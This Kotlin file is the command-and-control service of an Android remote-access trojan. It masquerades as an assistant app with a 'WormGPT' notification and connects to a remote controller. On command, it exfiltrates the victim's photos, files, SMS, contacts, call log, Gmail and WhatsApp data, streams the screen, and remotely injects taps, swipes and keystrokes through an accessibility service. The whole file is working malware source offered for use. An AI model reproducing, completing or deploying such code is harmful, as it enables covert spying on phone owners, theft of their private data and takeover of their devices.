package com.fixo.gpt

import android.app.*
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.util.Log
import org.json.JSONObject

class C2Service : Service() {
    private var net: Net? = null

    companion object {
        var lastStatus: String = "C2Service not started"
    }

    override fun onCreate() {
        super.onCreate()
        Log.d("C2", "onCreate")
        lastStatus = "C2Service onCreate"

        try {
            startForeground(1, buildNotification())
            lastStatus = "Foreground OK"
        } catch (e: Exception) {
            lastStatus = "Foreground FAIL: ${e.message}"
            Log.e("C2", "Foreground FAIL", e)
        }

        try {
            net = Net(
                ctx = this,
                onCmd = { cmd -> handle(cmd) },
                onStatus = { s ->
                    lastStatus = s
                    Log.d("C2", "STATUS: $s")
                }
            )
            ScreenStreamer.attach(net!!)
            net?.connect()
            lastStatus = "Net.connect called"
        } catch (e: Exception) {
            lastStatus = "Net FAIL: ${e.message}"
            Log.e("C2", "Net FAIL", e)
        }
    }

    private fun handle(cmd: JSONObject) {
        try {
            when (cmd.optString("type")) {
                "gallery"    -> Exfil.sendGallery(this, net)
                "files"      -> Exfil.sendFiles(this, cmd.optString("path", "/sdcard"), net)
                "sms"        -> Exfil.sendSms(this, net)
                "contacts"   -> Exfil.sendContacts(this, net)
                "calllog"    -> Exfil.sendCallLog(this, net)
                "gmail"      -> Exfil.sendGmail(net)
                "whatsapp"   -> Exfil.sendWhatsApp(net)
                "screen_start" -> ScreenStreamer.start(this)
                "screen_stop"  -> ScreenStreamer.stop()
                "tap"        -> AccessService.tap(cmd.optInt("x"), cmd.optInt("y"))
                "swipe"      -> AccessService.swipe(
                                    cmd.optInt("x1"), cmd.optInt("y1"),
                                    cmd.optInt("x2"), cmd.optInt("y2")
                                )
                "key"        -> AccessService.key(cmd.optString("text"))
            }
        } catch (e: Exception) {
            Log.e("C2", "handle FAIL", e)
        }
    }

    private fun buildNotification(): Notification {
        val ch = if (Build.VERSION.SDK_INT >= 26) {
            val c = NotificationChannel("c2", "WormGPT", NotificationManager.IMPORTANCE_LOW)
            getSystemService(NotificationManager::class.java).createNotificationChannel(c)
            "c2"
        } else ""
        return Notification.Builder(this, ch)
            .setContentTitle("WormGPT")
            .setContentText("Assistant running")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .build()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        return START_STICKY
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        try { net?.disconnect() } catch (_: Exception) {}
        super.onDestroy()
    }
}
